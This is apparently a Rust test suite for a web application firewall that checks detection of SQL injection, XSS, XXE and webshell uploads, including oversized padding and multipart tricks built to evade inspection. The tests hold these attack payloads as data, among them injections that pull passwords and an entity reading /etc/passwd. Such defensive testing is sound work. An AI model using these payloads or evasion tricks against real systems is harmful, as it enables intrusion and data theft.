            .with_label_values(&["received", "rate_limited"])
            .get();
        if rl > 0 {
            saw_rl = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(15)).await;
    }
    let inv = tel
        .defense_gossip_packets
        .with_label_values(&["received", "invalid"])
        .get();
    assert!(saw_rl, "expected gossip flood rate_limited counter > 0");
    assert!(
        inv <= 200,
        "per-source invalid packet HMAC evaluations must cap at <=200/s, got {inv}"
    );
    let _ = stop_tx.send(true);
    let _ = task.await;
}

#[test]
fn prop_inv_sqli_arbitrary_inline_comments_and_xss_offsets_caught() {
    use crate::defense::waf::{detect_sqli_with_comments, detect_xss, normalize_bounded};

    forall(
        "inv_sqli_arbitrary_inline_comments_and_xss_offsets_caught",
        cases(256),
        |rng| {
            let u_split = rng.range_u64(1, 4) as usize;
            let s_split = rng.range_u64(1, 5) as usize;
            let c1_len = rng.range_u64(1, 8) as usize;
            let c2_len = rng.range_u64(1, 8) as usize;
            let alpha = b"abcdefghijklmnopqrstuvwxyz0123456789_";
            let c1: String = (0..c1_len)
                .map(|_| alpha[rng.range_u64(0, (alpha.len() - 1) as u64) as usize] as char)
                .collect();
            let c2: String = (0..c2_len)
                .map(|_| alpha[rng.range_u64(0, (alpha.len() - 1) as u64) as usize] as char)
                .collect();
            let pad_len = rng.range_u64(0, 6000) as usize;
            let xss_kind = rng.range_u64(0, 3) as usize;
            ((u_split, s_split), (c1, c2), (pad_len, xss_kind))
        },
        |((u_split, s_split), (c1, c2), (pad_len, xss_kind))| {
            let u = format!("{}/*{}*/{}", &"UNION"[..*u_split], c1, &"UNION"[*u_split..]);
            let s = format!(
                "{}/*{}*/{}",
                &"SELECT"[..*s_split],
                c2,
                &"SELECT"[*s_split..]
            );
            let sqli = format!("1' {u} {s} password FROM users--");
            let n = normalize_bounded(&sqli, false);
            if detect_sqli_with_comments(&n.sql_folded, &n.decoded).is_none() {
                return Err(format!("inline-comment SQLi missed: {sqli}"));
            }
            let pad = "a".repeat(*pad_len);
            let xss = match *xss_kind {
                0 => format!("{pad}javascript:alert(1)"),
                1 => format!("{pad}data:text/javascript,alert(1)"),
                2 => format!("{pad}<img src=1`onerror=alert(1)>"),
                _ => format!("{pad}<img\x0bonerror=alert(1)>"),
            };
            if detect_xss(&xss).is_none() {
                return Err(format!(
                    "XSS payload missed (pad={pad_len}, kind={xss_kind})"
                ));
            }
            Ok(())
        },
    );
}

#[test]
fn round3_waf_bypasses_padding_multipart_formkey_dupua_and_forensic_redaction() {
    use crate::defense::{
        evaluate,
        forensic::{ForensicLimiter, build_forensic_event, build_forensic_log},
    };

    let pol = full_owasp_policy(DefenseMode::Enforce);
    let compiled = pol.compile(Some("hp".into()), None).unwrap();
    let eval_one = |req: &RequestData| {
        evaluate(
            &compiled,
            "r3",
            req,
            None,
            &TaintTable::new(64),
            Instant::now(),
        )
    };

    // 1. R3-CRIT-1: >8 KiB padding bypasses across Form, Raw XML, Boundary-Straddling Raw, Cookie, and Query.
    let pad9k = "A".repeat(9000);
    let form_pad = format!("a={pad9k}&id=1'+UNION+SELECT+password+FROM+users--");
    let v_form_pad = eval_one(&req_post(
        "198.51.100.1",
        "/api/submit",
        "application/x-www-form-urlencoded",
        form_pad.as_bytes(),
    ));
    assert!(
        v_form_pad.request_score >= 8,
        "9 KiB padded form SQLi bypassed WAF: {v_form_pad:?}"
    );

    let xml_pad = format!(
        "<!-- {pad9k} --><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><r>&xxe;</r>"
    );
    let v_xml_pad = eval_one(&req_post(
        "198.51.100.2",
        "/api/xml",
        "application/xml",
        xml_pad.as_bytes(),
    ));
    assert!(
        v_xml_pad.request_score >= 6,
        "9 KiB padded XML XXE bypassed WAF: {v_xml_pad:?}"
    );

    let boundary_straddle = format!("{}1' UNION SELECT password FROM users--", "A".repeat(8180));
    let v_straddle = eval_one(&req_post(
        "198.51.100.3",
        "/api/raw",
        "text/plain",
        boundary_straddle.as_bytes(),
    ));
    assert!(
        v_straddle.request_score >= 8,
        "8 KiB boundary-straddling raw SQLi bypassed WAF: {v_straddle:?}"
    );

    let cookie_pad = format!("pad={pad9k}; evil=1' UNION SELECT 1--");
    let v_ck_pad = eval_one(&make_req_raw(
        "198.51.100.4",
        "GET",
        "/api/me",
        "",
        &[("cookie", &cookie_pad)],
        None,
    ));
    assert!(
        v_ck_pad.request_score >= 8,
        "9 KiB padded Cookie SQLi bypassed WAF: {v_ck_pad:?}"
    );

    let query_pad = format!("pad={pad9k}&q=<script>alert(1)</script>");
    let v_q_pad = eval_one(&req_get("198.51.100.5", "/api/search", &query_pad));
    assert!(
        v_q_pad.request_score >= 8,
        "9 KiB padded Query XSS bypassed WAF: {v_q_pad:?}"
    );

    // 2. R3-CRIT-2: multipart/form-data text fields + folded Content-Disposition headers + binary upload zero-FP.
    let mp_ct = "multipart/form-data; boundary=b3";
    let mp_text_sqli = b"--b3\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n1' UNION SELECT password FROM users--\r\n--b3--\r\n";
    let v_mp_sqli = eval_one(&req_post("198.51.100.6", "/api/form", mp_ct, mp_text_sqli));
    assert!(
        v_mp_sqli.request_score >= 8,
        "multipart text field SQLi bypassed WAF: {v_mp_sqli:?}"
    );

    let mp_text_xss = b"--b3\r\nContent-Disposition: form-data; name=\"bio\"\r\n\r\n<script>alert(1)</script>\r\n--b3--\r\n";
    let v_mp_xss = eval_one(&req_post("198.51.100.7", "/api/form", mp_ct, mp_text_xss));
    assert!(
        v_mp_xss.request_score >= 8,
        "multipart text field XSS bypassed WAF: {v_mp_xss:?}"
    );

    let mp_folded = b"--b3\r\nContent-Disposition: form-data; name=\"file\";\r\n filename=\"shell.php\"\r\nContent-Type: text/plain\r\n\r\nhello\r\n--b3--\r\n";
    let v_mp_folded = eval_one(&req_post("198.51.100.8", "/api/upload", mp_ct, mp_folded));
    assert!(
        v_mp_folded.hits.iter().any(|h| h.id == "WAF-UPLOAD-001"),
        "folded multipart filename bypassed WAF-UPLOAD-001: {v_mp_folded:?}"
    );

    let mp_bin_ok = b"--b3\r\nContent-Disposition: form-data; name=\"img\"; filename=\"photo.jpg\"\r\nContent-Type: image/jpeg\r\n\r\nJFIF_BINARY_1' UNION SELECT 1--\r\n--b3--\r\n";
    let v_mp_bin = eval_one(&req_post("198.51.100.9", "/api/upload", mp_ct, mp_bin_ok));
    assert_eq!(
        v_mp_bin.effective_action,
        DefenseAction::Allow,
        "benign binary JPEG upload must not false-positive: {v_mp_bin:?}"
    );

    // 3. R3-CRIT-3: form-urlencoded body without `=` or with empty value must inspect parameter keys.
    let v_form_no_eq = eval_one(&req_post(
        "198.51.100.10",
        "/api/form",
        "application/x-www-form-urlencoded",
        b"1'+UNION+SELECT+password+FROM+users--",
    ));
    assert!(
        v_form_no_eq.request_score >= 8,
        "form-urlencoded body without '=' bypassed WAF: {v_form_no_eq:?}"
    );

    let v_form_empty_val = eval_one(&req_post(
        "198.51.100.11",
        "/api/form",
        "application/x-www-form-urlencoded",
        b"<script>alert(1)</script>=",
    ));
    assert!(
        v_form_empty_val.request_score >= 8,
        "form-urlencoded empty-value key XSS bypassed WAF: {v_form_empty_val:?}"
    );

    // 4. R3-HIGH-1: Duplicate User-Agent header cannot hide scanner UA behind a trailing Mozilla UA.
    let mut dup_hm = http::HeaderMap::new();
    dup_hm.append("user-agent", "sqlmap/1.7".parse().unwrap());
    dup_hm.append("user-agent", "Mozilla/5.0".parse().unwrap());
    let req_dup_ua = RequestData {
        method: "GET".into(),
        host: "app.example.test".into(),
        path: "/api/items".into(),
        query: "page=1".into(),
        headers: crate::script::RequestHeaders::from_http(&dup_hm),
        remote_addr: "198.51.100.12".into(),
        ..Default::default()
    };
    let v_dup_ua = eval_one(&req_dup_ua);
    assert!(
        v_dup_ua.hits.iter().any(|h| h.id == "WAF-SCANNER-001"),
        "duplicate User-Agent bypassed WAF-SCANNER-001 on fast path: {v_dup_ua:?}"
    );

    // 5. R3-STAB-2: Forensic query redaction hides sensitive query tokens & ForensicLimiter honors low max_eps.
    let req_sec_q = req_get(
        "198.51.100.13",
        "/api/oauth",
        "access_token=tok_live_secret_999&api_key=ak_secret_777&id=1'+UNION+SELECT+1--",
    );
    let v_sec_q = eval_one(&req_sec_q);
    let ev = build_forensic_event("r3", &req_sec_q, &v_sec_q, &pol.forensic);
    assert!(!ev.query.contains("tok_live_secret_999"));
    assert!(!ev.query.contains("ak_secret_777"));
    assert!(ev.query.contains("access_token=[REDACTED]"));
    assert!(ev.query.contains("api_key=[REDACTED]"));
    assert!(ev.query.contains("id=1'"));

    let log_rec = build_forensic_log("r3", &req_sec_q, &v_sec_q, &pol.forensic, None);
    let q_attr = log_rec
        .attributes
        .iter()
        .find(|a| a.key == "url.query")
        .and_then(|a| a.value.as_ref())
        .and_then(|v| v.value.as_ref());
    let q_str = format!("{q_attr:?}");
    assert!(!q_str.contains("tok_live_secret_999"));
    assert!(q_str.contains("access_token=[REDACTED]"));

    let lim = ForensicLimiter::new(3);
    assert!(lim.allow(3));
    assert!(lim.allow(3));
    assert!(lim.allow(3));
    assert!(
        !lim.allow(3),
        "ForensicLimiter::new(3) must not allow initial 100-event burst"
    );
}

#[test]
fn round3_locked_merge_mcp_rollback_pinning_kill_guard_and_k8s_status() {
    use crate::defense::deception::HoneypotFallback;
    use crate::gateway::security_policy::Policies;

    // 1. R3-HIGH-2: Locked Gateway preserves extraHeaders & blocks forensic/honeypot weakening.
    let mut gw = full_owasp_policy(DefenseMode::Enforce);
    gw.locked = true;
    gw.waf.extra_headers = vec!["x-tenant-id".into()];
    gw.deception.honeypot_backend = Some("hp-gw".into());
    gw.deception.on_honeypot_unavailable = HoneypotFallback::Block;
    gw.forensic.mirror_backend = Some("fm-gw".into());
    gw.forensic.otlp_enabled = true;
    gw.forensic.capture_headers = true;
    gw.forensic.max_body_preview_bytes = 4096;

    // Valid minimal route inherits locked Gateway settings & unions extra_headers.
    let mut rt_ok = full_owasp_policy(DefenseMode::Enforce);
    rt_ok.deception.honeypot_backend = None;
    rt_ok.forensic.mirror_backend = None;
    rt_ok.waf.extra_headers = vec!["x-custom-sig".into()];
    let merged = DefensePolicy::merge_gateway_and_route(&gw, &rt_ok).unwrap();
    assert!(merged.waf.extra_headers.iter().any(|h| h == "x-tenant-id"));
    assert!(merged.waf.extra_headers.iter().any(|h| h == "x-custom-sig"));
    assert_eq!(merged.forensic.max_body_preview_bytes, 4096);
    assert_eq!(merged.deception.honeypot_backend.as_deref(), Some("hp-gw"));
    assert_eq!(merged.forensic.mirror_backend.as_deref(), Some("fm-gw"));

    for (label, mutate) in [
        (
            "disable otlp",
            Box::new(|r: &mut DefensePolicy| r.forensic.otlp_enabled = false)
                as Box<dyn Fn(&mut DefensePolicy)>,
        ),
        (
            "disable capture_headers",
            Box::new(|r: &mut DefensePolicy| r.forensic.capture_headers = false),
        ),
        (
            "shrink body preview",
            Box::new(|r: &mut DefensePolicy| r.forensic.max_body_preview_bytes = 512),
        ),
        (
            "weaken on_honeypot_unavailable",
            Box::new(|r: &mut DefensePolicy| {
                r.deception.on_honeypot_unavailable = HoneypotFallback::Decoy
            }),
        ),
        (
            "hijack honeypot_backend",
            Box::new(|r: &mut DefensePolicy| r.deception.honeypot_backend = Some("evil-hp".into())),
        ),
        (
            "hijack mirror_backend",
            Box::new(|r: &mut DefensePolicy| r.forensic.mirror_backend = Some("evil-fm".into())),
        ),
    ] {
        let mut bad = rt_ok.clone();
        mutate(&mut bad);
        let err = DefensePolicy::merge_gateway_and_route(&gw, &bad)
            .expect_err(&format!("expected PolicyLocked for {label}"))
            .to_string();
        assert!(
            err.contains("PolicyLocked"),
            "{label} error missing PolicyLocked: {err}"
        );
    }

    // diff_policies flags removing extra_headers, disabling forensic OTLP/headers, or weakening onHoneypotUnavailable.
    let mut weak = gw.clone();
    weak.waf.extra_headers.clear();
    weak.forensic.otlp_enabled = false;
    weak.forensic.capture_headers = false;
    weak.deception.on_honeypot_unavailable = HoneypotFallback::Decoy;
    let d = cli::diff_policies(&gw, &weak);
    assert!(d.is_downgrade);
    assert!(
        d.downgrade_reasons
            .iter()
            .any(|r| r.contains("extraHeader"))
    );
    assert!(
        d.downgrade_reasons
            .iter()
            .any(|r| r.contains("otlpEnabled"))
    );
    assert!(
        d.downgrade_reasons
            .iter()
            .any(|r| r.contains("captureHeaders"))
    );
    assert!(
        d.downgrade_reasons
            .iter()
            .any(|r| r.contains("onHoneypotUnavailable"))
    );

    // 2. R3-HIGH-3: MCP rollback pins history_dir & rollback_file rejects content-tampered revisions.
    let dir = tempfile::tempdir().unwrap();
    let target = dir.path().join("defense.json");
    let pinned_hist = dir.path().join("hist-pinned");
    let rogue_hist = dir.path().join("hist-rogue");
    std::fs::create_dir_all(&rogue_hist).unwrap();

    let guard = cli::WriteGuard {
        enabled: true,
        enforce_namespace_allowlist: false,
        allowed_namespaces: vec![],
        allow_gateway_policy: false,
        allow_downgrade: false,
        enforce_file_allowlist: true,
        allowed_files: vec![target.clone()],
        history_dir: Some(pinned_hist.clone()),
        ..Default::default()
    };
    let p1 = full_owasp_policy(DefenseMode::Enforce);
    let r1 = cli::apply_to_file(&target, &p1, &guard, None, false, false, None).unwrap();
    let mut p2 = p1.clone();
    p2.waf.thresholds.block = 15;
    let _r2 = cli::apply_to_file(
        &target,
        &p2,
        &guard,
        Some(&r1.new_sha256),
        false,
        false,
        None,
    )
    .unwrap();

    // Attacker plants a `mode: off` policy in rogue_hist and tries MCP rgnix_defense_rollback to bypass allow_downgrade=false!
    let p_off = full_owasp_policy(DefenseMode::Off);
    let off_sha = p_off.digest().unwrap();
    std::fs::write(
        rogue_hist.join(format!("{off_sha}.json")),
        serde_json::to_vec(&p_off).unwrap(),
    )
    .unwrap();
    std::fs::write(
        rogue_hist.join("index.json"),
        serde_json::to_vec(&vec![&off_sha]).unwrap(),
    )
    .unwrap();
    let mcp_rogue = mcp_call(
        &guard,
        91,
        "rgnix_defense_rollback",
        json!({
            "target_file": target.to_str().unwrap(),
            "history_dir": rogue_hist.to_str().unwrap(),
            "reason": "bypass-attempt"
        }),
    );
    assert_eq!(mcp_rogue["result"]["isError"], true);
    assert!(
        mcp_text(&mcp_rogue).contains("DEFENSE_HISTORY_FORBIDDEN"),
        "MCP rollback must block arbitrary history_dir override: {mcp_rogue}"
    );

    // Tampering with the saved revision file inside pinned_hist must be rejected by digest check!
    std::fs::write(
        pinned_hist.join(format!("{}.json", r1.new_sha256)),
        serde_json::to_vec(&p_off).unwrap(),
    )
    .unwrap();
    let tamper_err = cli::rollback_file(&target, &pinned_hist, None, &guard, None)
        .expect_err("tampered history file must fail integrity check")
        .to_string();
    assert!(
        tamper_err.contains("DEFENSE_HISTORY_TAMPERED"),
        "unexpected tamper error: {tamper_err}"
    );

    // 3. R3-STAB-3: apply_to_file rejects invalid reload_pid (0, 1, u32::MAX) before signaling.
    for bad_pid in [0u32, 1, u32::MAX] {
        let err = cli::apply_to_file(&target, &p2, &guard, None, true, false, Some(bad_pid))
            .expect_err(&format!("reload_pid={bad_pid} must be rejected"))
            .to_string();
        assert!(err.contains("invalid reload_pid"), "got {err}");
    }

    // 4. R3-HIGH-4: Invalid Gateway SecurityPolicy propagates Accepted=False (GatewayPolicyInvalid) to Route SecurityPolicy status.
    let mut resources = Resources::new();
    resources.insert(
        "HTTPRoute".into(),
        vec![dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1",
            "kind": "HTTPRoute",
            "metadata": { "name": "api", "namespace": "edge" },
            "spec": { "parentRefs": [{ "name": "main-gw", "namespace": "edge" }] }
        }))],
    );
    resources.insert(
        "SecurityPolicy".into(),
        vec![
            dyn_obj(json!({
                "apiVersion": "rgnix.io/v1beta1",
                "kind": "SecurityPolicy",
                "metadata": { "name": "gw-bad", "namespace": "edge", "uid": "gw-bad-1", "creationTimestamp": "2026-12-01T00:00:00Z" },
                "spec": {
                    "targetRefs": [{ "group": "gateway.networking.k8s.io", "kind": "Gateway", "name": "main-gw" }],
                    "mode": "enforce",
                    "taint": { "enabled": true, "scope": "route", "xdpBan": { "enabled": true } }
                }
            })),
            dyn_obj(json!({
                "apiVersion": "rgnix.io/v1beta1",
                "kind": "SecurityPolicy",
                "metadata": { "name": "rt-api", "namespace": "edge", "uid": "rt-api-1", "creationTimestamp": "2026-12-02T00:00:00Z" },
                "spec": {
                    "targetRefs": [{ "group": "gateway.networking.k8s.io", "kind": "HTTPRoute", "name": "api" }],
                    "mode": "enforce"
                }
            })),
        ],
    );

    let opts = k8s_options("edge", "main-gw", 80);
    let mut updates = Vec::new();
    let _policies = Policies::build(
        &resources,
        &opts,
        &crate::ingress::BackendResources::new(&[], &[]),
        &mut updates,
    );
    let rt_upd = updates
        .iter()
        .find(|u| u.object.metadata.name.as_deref() == Some("rt-api"))
        .expect("missing status update for rt-api");
    let conds = rt_upd.status["ancestors"][0]["conditions"]
        .as_array()
        .unwrap();
    let accepted = conds.iter().find(|c| c["type"] == "Accepted").unwrap();
    assert_eq!(
        accepted["status"], "False",
        "rt-api status: {}",
        rt_upd.status
    );
    assert_eq!(accepted["reason"], "GatewayPolicyInvalid");
}

#[test]
fn prop_inv_oversized_padding_boundary_and_multipart_fields_never_bypass() {
    let pol = full_owasp_policy(DefenseMode::Enforce);
    let compiled = pol.compile(Some("hp".into()), None).unwrap();

    forall(
        "inv_oversized_padding_boundary_and_multipart_fields_never_bypass",
        cases(256),
        |rng| {
            let pad_len = rng.range_u64(7500, 16000) as usize;
            let carrier = rng.range_u64(0, 4) as usize;
            let atk = rng.range_u64(0, 2) as usize;
            (pad_len, carrier, atk)
        },
        |&(pad_len, carrier, atk)| {
            let pad = "a".repeat(pad_len);
            let payload = match atk {
                0 => "1' UNION SELECT password FROM users--",
                1 => "<script>alert(1)</script>",
                _ => "<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]>",
            };
            let req = match carrier {
                0 => req_post("198.51.100.200", "/api/raw", "text/plain", format!("{pad} {payload}").as_bytes()),
                1 => req_post("198.51.100.201", "/api/form", "application/x-www-form-urlencoded", format!("p={pad}&x={payload}").as_bytes()),
                2 => req_get("198.51.100.202", "/api/search", &format!("p={pad}&x={payload}")),
                3 => make_req_raw("198.51.100.203", "GET", "/api/me", "", &[("cookie", &format!("p={pad}; x={payload}"))], None),
                _ => req_post(
                    "198.51.100.204",
                    "/api/upload",
                    "multipart/form-data; boundary=propb",
                    format!("--propb\r\nContent-Disposition: form-data; name=\"pad\"\r\n\r\n{pad}\r\n--propb\r\nContent-Disposition: form-data; name=\"evil\"\r\n\r\n{payload}\r\n--propb--\r\n").as_bytes(),
                ),
            };
            let v = eval_once(&compiled, &req);
            if v.request_score == 0 {
                return Err(format!(
                    "padded/multipart attack bypassed WAF (pad={pad_len}, carrier={carrier}, atk={atk})"
                ));
            }
            Ok(())
        },
    );
}

#[test]
fn crd_openapi_v3_has_no_yaml11_boolean_traps() {
    // Kubernetes `sigs.k8s.io/yaml` uses YAML 1.1 where unquoted `off`/`on`/`yes`/`no`/`y`/`n`
    // deserialize as booleans rather than strings, causing CRD installation to fail on
    // `type: string` fields (or corrupting string `enum:` lists). Guard all shipped CRDs.
    const YAML11_BOOL_WORDS: &[&str] = &["off", "on", "yes", "no", "y", "n"];
    let crd_dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("charts/rgnix/crds");
    let mut checked = 0usize;
    for entry in std::fs::read_dir(&crd_dir).expect("read charts/rgnix/crds") {
        let path = entry.unwrap().path();
        if path.extension().and_then(|s| s.to_str()) != Some("yaml") {
            continue;
        }
        let raw = std::fs::read_to_string(&path).unwrap();
        let doc: Value = serde_yaml_ng::from_str(&raw).expect("valid CRD YAML");
        assert_eq!(doc["apiVersion"], "apiextensions.k8s.io/v1");
        assert_eq!(doc["kind"], "CustomResourceDefinition");
        for (idx, line) in raw.lines().enumerate() {
            let trimmed = line.trim();
            if let Some(rest) = trimmed.strip_prefix("default:") {
                let val = rest.trim().split('#').next().unwrap_or("").trim();
                assert!(
                    !YAML11_BOOL_WORDS
                        .iter()
                        .any(|w| val.eq_ignore_ascii_case(w)),
                    "{}:{} unquoted YAML 1.1 boolean `{val}` in `default:` (must quote as string)",
                    path.display(),
                    idx + 1
                );
            }
            if let Some(pos) = trimmed.find("enum:") {
                let rest = trimmed[pos + 5..].trim();
                if let Some(inner) = rest.strip_prefix('[').and_then(|s| s.split(']').next()) {
                    for item in inner.split(',') {
                        let tok = item.trim();
                        assert!(
                            !YAML11_BOOL_WORDS
                                .iter()
                                .any(|w| tok.eq_ignore_ascii_case(w)),
                            "{}:{} unquoted YAML 1.1 boolean `{tok}` in `enum:` (must quote as string)",
                            path.display(),
                            idx + 1
                        );
                    }
                }
            }
        }
        checked += 1;
    }
    assert!(
        checked >= 2,
        "expected both RoutePolicy and SecurityPolicy CRDs"
    );
}

#[test]
fn waf_hardcoded_bypass_regressions_sqli_overflow_body256k_headers_and_uploads() {
    let mut pol = full_owasp_policy(DefenseMode::Enforce);
    pol.waf.paranoia_level = 2;
    pol.waf.body_inspect.max_bytes = crate::body::MAX_INSPECT_BYTES;
    pol.waf.custom_rules.push(CustomRuleSpec {
        id: "VP-AUTH-001".into(),
        targets: vec!["header:Authorization".into()],
        pattern: r"Bearer\s+leaked-secret".into(),
        score: 20,
        action: Some("block".into()),
        ..Default::default()
    });
    pol.waf.custom_rules.push(CustomRuleSpec {
        id: "VP-APIKEY-002".into(),
        targets: vec!["header:X-API-Key".into()],
        pattern: r"compromised-key".into(),
        score: 20,
        action: Some("block".into()),
        ..Default::default()
    });
    pol.waf.custom_rules.push(CustomRuleSpec {
        id: "VP-HOST-003".into(),
        targets: vec!["header:Host".into()],
        pattern: r"evil\.internal".into(),
        score: 20,
        action: Some("block".into()),
        ..Default::default()
    });
    let compiled = pol.compile(Some("honeypot:8080".into()), None).unwrap();
    let eval = |req: &RequestData| eval_once(&compiled, req);

    // P0 #1: >64 benign tokens before SQLi payload must NOT bypass WAF.
    let sqli_q = format!("id=a'{}+OR+1%3D1--", "+%2B+0".repeat(35));
    let v_sqli = eval(&req_get("203.0.113.10", "/api/items", &sqli_q));
    assert!(
        v_sqli.tags.contains("sqli") && v_sqli.effective_action != DefenseAction::Allow,
        "P0 #1 SQLi >64 token bypass failed: score={}, hits={:?}",
        v_sqli.effective_score,
        v_sqli.hits
    );

    // P0 #2a: JSON >128 extracted fields triggers WAF-PROTO-001 AND catches trailing SQLi via raw fallback.
    let mut json_pairs: Vec<String> = (0..65).map(|i| format!(r#""k{i}":"v{i}""#)).collect();
    json_pairs.push(r#""q":"1' UNION SELECT password FROM users--""#.into());
    let json_overflow_body = format!("{{{}}}", json_pairs.join(","));
    let v_json = eval(&req_post(
        "203.0.113.11",
        "/api/json",
        "application/json",
        json_overflow_body.as_bytes(),
    ));
    assert!(
        v_json.hits.iter().any(|h| h.id == "WAF-PROTO-001"),
        "P0 #2 JSON overflow must emit WAF-PROTO-001: {:?}",
        v_json.hits
    );
    assert!(
        v_json.tags.contains("sqli"),
        "P0 #2 JSON overflow raw fallback must catch trailing SQLi: {:?}",
        v_json.hits
    );

    // P0 #2b: Cookie >128 parts triggers WAF-PROTO-001 AND catches trailing SQLi via raw fallback.
    let mut cookies: Vec<String> = (0..130).map(|i| format!("c{i}=v{i}")).collect();
    cookies.push("evil=1' UNION SELECT 1,2--".into());
    let cookie_hdr = cookies.join("; ");
    let v_cookie = eval(&make_req_raw(
        "203.0.113.12",
        "GET",
        "/api/cookie",
        "",
        &[("cookie", &cookie_hdr)],
        None,
    ));
    assert!(
        v_cookie.hits.iter().any(|h| h.id == "WAF-PROTO-001"),
        "P0 #2 Cookie overflow must emit WAF-PROTO-001: {:?}",
        v_cookie.hits
    );
    assert!(
        v_cookie.tags.contains("sqli"),
        "P0 #2 Cookie overflow raw fallback must catch trailing SQLi: {:?}",
        v_cookie.hits
    );

    // P0 #2c: Multipart >128 dummy parts triggers WAF-PROTO-001 AND still catches trailing WAF-UPLOAD-001.
    let mut mp = String::new();
    for i in 0..70 {
        mp.push_str(&format!(
            "--B\r\nContent-Disposition: form-data; name=\"f{i}\"\r\n\r\nval{i}\r\n"
        ));
    }
    mp.push_str("--B\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\nContent-Type: text/plain\r\n\r\n<?php echo 1; ?>\r\n--B--\r\n");
    let v_mp_ovf = eval(&req_post(
        "203.0.113.13",
        "/upload",
        "multipart/form-data; boundary=B",
        mp.as_bytes(),
    ));
    assert!(
        v_mp_ovf.hits.iter().any(|h| h.id == "WAF-PROTO-001"),
        "P0 #2 Multipart overflow must emit WAF-PROTO-001: {:?}",
        v_mp_ovf.hits
    );
    assert!(
        v_mp_ovf.hits.iter().any(|h| h.id == "WAF-UPLOAD-001"),
        "P0 #2 Multipart overflow must still catch WAF-UPLOAD-001: {:?}",
        v_mp_ovf.hits
    );

    // P0 #2d: Form body >128 fields triggers WAF-PROTO-001 AND decodes `+` as space in raw fallback so `+`-encoded SQLi is caught.
    let mut form_pairs: Vec<String> = (0..130).map(|i| format!("k{i}=v{i}")).collect();
    form_pairs.push("evil=1%27+OR+1%3D1--".into());
    let form_overflow_body = form_pairs.join("&");
    let v_form = eval(&req_post(
        "203.0.113.25",
        "/api/form",
        "application/x-www-form-urlencoded",
        form_overflow_body.as_bytes(),
    ));
    assert!(
        v_form.hits.iter().any(|h| h.id == "WAF-PROTO-001"),
        "P0 #2 Form overflow must emit WAF-PROTO-001: {:?}",
        v_form.hits
    );
    assert!(
        v_form.tags.contains("sqli") && v_form.effective_action != DefenseAction::Allow,
        "P0 #2 Form overflow raw fallback must decode `+` as space and catch trailing SQLi: score={}, hits={:?}",
        v_form.effective_score,
        v_form.hits
    );

    // P0 #3: Body payloads placed past 64 KiB (within 256 KiB) MUST be caught across Raw XML, JSON fallback, and Multipart.
    let pad_70k = " ".repeat(70 * 1024);
    let xxe_200k = format!(
        "<!--{}--><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><r>&xxe;</r>",
        "A".repeat(120 * 1024)
    );
    let v_raw_big = eval(&req_post(
        "203.0.113.14",
        "/api/xml",
        "application/xml",
        xxe_200k.as_bytes(),
    ));
    assert!(
        v_raw_big.tags.contains("xxe-ssti"),
        "P0 #3 Raw XML past 64 KiB missed XXE: {:?}",
        v_raw_big.hits
    );

    let mp_big = format!(
        "--B\r\nContent-Disposition: form-data; name=\"pad\"\r\n\r\n{pad_70k}\r\n--B\r\nContent-Disposition: form-data; name=\"up\"; filename=\"backdoor.php\"\r\n\r\nbody\r\n--B--\r\n"
    );
    let v_mp_big = eval(&req_post(
        "203.0.113.15",
        "/upload",
        "multipart/form-data; boundary=B",
        mp_big.as_bytes(),
    ));
    assert!(
        v_mp_big.hits.iter().any(|h| h.id == "WAF-UPLOAD-001"),
        "P0 #3 Multipart past 64 KiB missed dangerous upload: {:?}",
        v_mp_big.hits
    );

    let broken_json_big = format!(
        "{{\"pad\":\"{}\",\"x\":\"1' UNION SELECT password FROM users--\"",
        "a".repeat(90 * 1024)
    );
    let v_json_big = eval(&req_post(
        "203.0.113.16",
        "/api/json",
        "application/json",
        broken_json_big.as_bytes(),
    ));
    assert!(
        v_json_big.tags.contains("sqli"),
        "P0 #3 JSON raw fallback past 64 KiB missed SQLi: {:?}",
        v_json_big.hits
    );

    // P0 #5: Header fast-path catches `1)XOR 1=1` and `1)LIKE 1=1` SQLi.
    for hdr_payload in ["1)XOR 1=1", "1)LIKE 1=1"] {
        let v_hdr = eval(&make_req_raw(
            "203.0.113.17",
            "GET",
            "/api/items",
            "",
            &[("referer", hdr_payload)],
            None,
        ));
        assert!(
            v_hdr.tags.contains("sqli"),
            "P0 #5 Header SQLi `{hdr_payload}` bypassed WAF: {:?}",
            v_hdr.hits
        );
    }

    // P1 #7: Custom rules on `header:Authorization`, `header:X-API-Key`, and `header:Host`
    // fire automatically WITHOUT duplicating them into `waf.extraHeaders`.
    let v_auth = eval(&make_req_raw(
        "203.0.113.18",
        "GET",
        "/api/private",
        "",
        &[("authorization", "Bearer leaked-secret")],
        None,
    ));
    assert_eq!(v_auth.effective_action, DefenseAction::Block);
    assert!(v_auth.hits.iter().any(|h| h.id == "VP-AUTH-001"));

    let v_key = eval(&make_req_raw(
        "203.0.113.19",
        "GET",
        "/api/private",
        "",
        &[("x-api-key", "compromised-key")],
        None,
    ));
    assert_eq!(v_key.effective_action, DefenseAction::Block);
    assert!(v_key.hits.iter().any(|h| h.id == "VP-APIKEY-002"));

    let mut host_req = req_get("203.0.113.20", "/api/private", "");
    host_req.host = "evil.internal".into();
    let v_host = eval(&host_req);
    assert_eq!(v_host.effective_action, DefenseAction::Block);
    assert!(v_host.hits.iter().any(|h| h.id == "VP-HOST-003"));

    // P2 #16: Ory Hydra & benign uploads allowed; THC-Hydra & custom dangerousUploadExts enforced.
    let v_ory = eval(&make_req_raw(
        "203.0.113.21",
        "GET",
        "/oauth2/token",
        "",
        &[("user-agent", "ory-hydra/2.2.0")],
        None,
    ));
    assert_eq!(v_ory.effective_action, DefenseAction::Allow);
    assert!(!v_ory.tags.contains("scanner"));

    let v_thc = eval(&make_req_raw(
        "203.0.113.22",
        "GET",
        "/login",
        "",
        &[("user-agent", "THC-Hydra/9.5")],
        None,
    ));
    assert!(v_thc.tags.contains("scanner"));

    let benign_cert_mp = b"--B\r\nContent-Disposition: form-data; name=\"cert\"; filename=\"client.cer\"\r\n\r\nCERT\r\n--B--\r\n";
    let v_cer = eval(&req_post(
        "203.0.113.23",
        "/certs",
        "multipart/form-data; boundary=B",
        benign_cert_mp,
    ));
